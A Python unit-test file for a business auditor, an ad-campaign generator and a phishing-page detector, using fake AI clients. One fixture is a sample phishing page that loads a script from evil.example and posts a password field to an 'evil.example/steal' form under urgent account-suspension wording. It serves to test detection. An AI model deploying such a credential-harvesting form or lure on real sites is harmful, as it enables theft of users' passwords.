"""Tests for auditor, ad engine, and cyber defense (no network access)."""

import os
import tempfile
import unittest
from unittest import mock

from core.ad_generator import MetaAdCampaignEngine
from core.business_auditor import AIBusinessAuditor
from core.cyber_defense import CyberDefenseAuditor

LEAD = {
    "name": "Daveyton Panel Beaters",
    "category": "Automotive Repair",
    "location": "Daveyton, Benoni",
    "has_website": False,
    "website_url": None,
    "phone": "+27 11 555 0192",
}

AUDIT_KEYS = {
    "business_name", "category", "digital_status", "loopholes_identified",
    "strategic_recommendations", "recommended_automations",
    "growth_prediction", "compliance_notice", "pitch_hook",
}

CLEAN_HTML = """<!DOCTYPE html><html><head><title>Shop</title>
<script src="https://cdn.tailwindcss.com"></script></head>
<body><h1>Welcome</h1><a href="https://wa.me/27123456789">Chat</a>
<a href="/contact">Contact</a></body></html>"""

PHISH_HTML = """<html><head><title>Verify</title>
<script src="http://evil.example/x.js"></script></head>
<body><p>Urgent: verify your account now, account suspended.</p>
<form action="http://evil.example/steal"><input type="password" name="pw">
<input type="submit"></form>
<a href="javascript:steal()">click</a></body></html>"""


class FakeClient:
    def __init__(self, text="AI SAYS HI", configured=True):
        self.text = text
        self.is_configured = configured
        self.model = "muse-spark-1.3"
        self.prompts = []

    def generate_text(self, prompt, **kwargs):
        self.prompts.append(prompt)
        return self.text


class RaisingClient(FakeClient):
    def __init__(self):
        super().__init__(configured=True)

    def generate_text(self, prompt, **kwargs):
        raise RuntimeError("boom")


class TestBusinessAuditor(unittest.TestCase):
    def test_offline_keeps_baseline(self):
        result = AIBusinessAuditor(client=FakeClient(configured=False)).perform_deep_audit(LEAD)
        self.assertTrue(AUDIT_KEYS.issubset(result))
        self.assertFalse(result["ai_powered"])
        self.assertIsNone(result["ai_analysis"])
        self.assertTrue(result["loopholes_identified"])

    def test_online_uses_shared_client(self):
        client = FakeClient()
        result = AIBusinessAuditor(client=client).perform_deep_audit(LEAD)
        self.assertTrue(result["ai_powered"])
        self.assertEqual(result["ai_analysis"], "AI SAYS HI")
        self.assertEqual(result["ai_model"], "muse-spark-1.3")
        self.assertEqual(len(client.prompts), 1)
        self.assertIn("Daveyton Panel Beaters", client.prompts[0])
        self.assertIn("loophole", client.prompts[0].lower())

    def test_api_failure_falls_back_to_baseline(self):
        result = AIBusinessAuditor(client=RaisingClient()).perform_deep_audit(LEAD)
        self.assertFalse(result["ai_powered"])
        self.assertTrue(AUDIT_KEYS.issubset(result))

    def test_default_client_model(self):
        with mock.patch.dict(os.environ, {}, clear=True):
            auditor = AIBusinessAuditor()
        self.assertEqual(auditor.client.model, "muse-spark-1.3")


class TestAdGenerator(unittest.TestCase):
    def test_offline_keeps_baseline(self):
        engine = MetaAdCampaignEngine(client=FakeClient(configured=False))
        result = engine.generate_campaign_strategy(LEAD, monthly_budget_zar=600)
        self.assertEqual(result["budget"]["monthly_budget"], "R 600")
        self.assertEqual(result["budget"]["currency"], "ZAR")
        self.assertEqual(result["ad_creative"]["call_to_action"], "SEND_WHATSAPP_MESSAGE")
        self.assertIn("https://wa.me/27", result["ad_creative"]["whatsapp_destination"])
        self.assertFalse(result["ai_powered"])
        self.assertIsNone(result["ai_creative"])

    def test_online_attaches_ai_creative(self):
        creative = '{"headline": "Sawubona H", "primary_text": "Chat on WhatsApp"}'
        client = FakeClient(text=creative)
        engine = MetaAdCampaignEngine(client=client)
        result = engine.generate_campaign_strategy(LEAD, monthly_budget_zar=600)
        self.assertTrue(result["ai_powered"])
        self.assertEqual(result["ai_model"], "muse-spark-1.3")
        self.assertEqual(result["ai_creative"]["headline"], "Sawubona H")
        self.assertIn("Daveyton Panel Beaters", client.prompts[0])
        self.assertIn("R 600", client.prompts[0])

    def test_non_json_creative_kept_as_raw(self):
        client = FakeClient(text="just some copy")
        engine = MetaAdCampaignEngine(client=client)
        result = engine.generate_campaign_strategy(LEAD)
        self.assertTrue(result["ai_powered"])
        self.assertEqual(result["ai_creative"], {"raw": "just some copy"})

    def test_default_client_model(self):
        with mock.patch.dict(os.environ, {}, clear=True):
            engine = MetaAdCampaignEngine()
        self.assertEqual(engine.client.model, "muse-spark-1.3")


class TestCyberDefense(unittest.TestCase):
    def test_clean_page_scores_high(self):
        auditor = CyberDefenseAuditor(client=FakeClient(configured=False))
        result = auditor.audit_asset(CLEAN_HTML, business_name="Shop")
        self.assertGreaterEqual(result["trust_score"], 80)
        self.assertEqual(result["risk_level"], "Low")
        self.assertEqual(result["findings"], [])

    def test_phishing_page_scores_low(self):
        auditor = CyberDefenseAuditor(client=FakeClient(configured=False))
        result = auditor.audit_asset(PHISH_HTML, business_name="Shop")
        codes = {f["code"] for f in result["findings"]}
        self.assertTrue({"external_form_action", "insecure_credential_capture",
                         "phishing_lure_language"}.issubset(codes))
        self.assertLess(result["trust_score"], 50)
        self.assertIn(result["risk_level"], ("High", "Critical"))
        self.assertTrue(result["recommendations"])

    def test_regex_fallback_matches(self):
        auditor = CyberDefenseAuditor(client=FakeClient(configured=False))
        with mock.patch("core.cyber_defense.bs4", None):
            result = auditor.audit_asset(PHISH_HTML, business_name="Shop")
        codes = {f["code"] for f in result["findings"]}
        self.assertTrue({"external_form_action", "insecure_credential_capture",
                         "phishing_lure_language"}.issubset(codes))
        self.assertLess(result["trust_score"], 50)

    def test_online_review_uses_shared_client(self):
        client = FakeClient(text="verdict: phishy")
        auditor = CyberDefenseAuditor(client=client)
        result = auditor.audit_asset(PHISH_HTML, business_name="Shop")
        self.assertTrue(result["ai_powered"])
        self.assertEqual(result["ai_analysis"], "verdict: phishy")
        self.assertEqual(result["ai_model"], "muse-spark-1.3")
        self.assertIn("phishing", client.prompts[0].lower())

    def test_audit_file_and_missing_path(self):
        auditor = CyberDefenseAuditor(client=FakeClient(configured=False))
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "index.html")
            with open(path, "w", encoding="utf-8") as f:
                f.write(CLEAN_HTML)
            result = auditor.audit_file(path, business_name="Tmp")
            self.assertEqual(result["source"], path)
            self.assertGreaterEqual(result["trust_score"], 80)
        with self.assertRaises(FileNotFoundError):
            auditor.audit_file(os.path.join(tmp, "nope.html"))

    def test_default_client_model(self):
        with mock.patch.dict(os.environ, {}, clear=True):
            auditor = CyberDefenseAuditor()
        self.assertEqual(auditor.client.model, "muse-spark-1.3")


if __name__ == "__main__":
    unittest.main()
